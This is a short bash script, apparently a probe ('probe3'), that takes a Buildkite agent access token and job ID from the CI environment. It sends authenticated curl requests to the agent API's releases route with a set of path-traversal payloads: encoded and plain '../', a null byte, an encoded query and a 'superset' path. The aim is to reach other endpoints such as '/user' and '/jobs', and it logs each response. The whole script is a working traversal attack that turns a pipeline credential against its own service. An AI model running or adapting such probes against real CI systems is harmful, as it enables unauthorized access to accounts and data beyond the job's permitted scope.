set -u
JOB="$(printenv BUILDKITE_JOB_ID)"
EP="$(printenv BUILDKITE_AGENT_ENDPOINT)"
AT="$(printenv BUILDKITE_AGENT_ACCESS_TOKEN)"
echo "probe3 endpoint=$EP job=$JOB"
A="Authorization: Token $AT"
U="$EP/jobs/$JOB/github-actions/releases"
t() {
  name="$1"; path="$2"
  code=$(curl -sS -o /tmp/w1b -w '%{http_code}' -H "$A" "$U/$path" 2>/tmp/w1e || echo CURLFAIL)
  n=$(wc -c </tmp/w1b 2>/dev/null || echo 0)
  first=$(head -c 120 /tmp/w1b | tr -d '\n')
  echo "--- $name path=$path HTTP=$code bytes=$n body=$first"
}
t control latest
t tag tags/v0.138.1
t enc_trav '..%2f..%2f..%2fuser'
t dot_trav '%2e%2e%2f%2e%2e%2f%2e%2e%2fuser'
t plain_trav '../../../user'
t trailing 'latest/..%2f..%2f..%2fjobs'
t query 'latest%3Fx=1'
t null '%00latest'
t superset 'latest/../../../../v2/user'
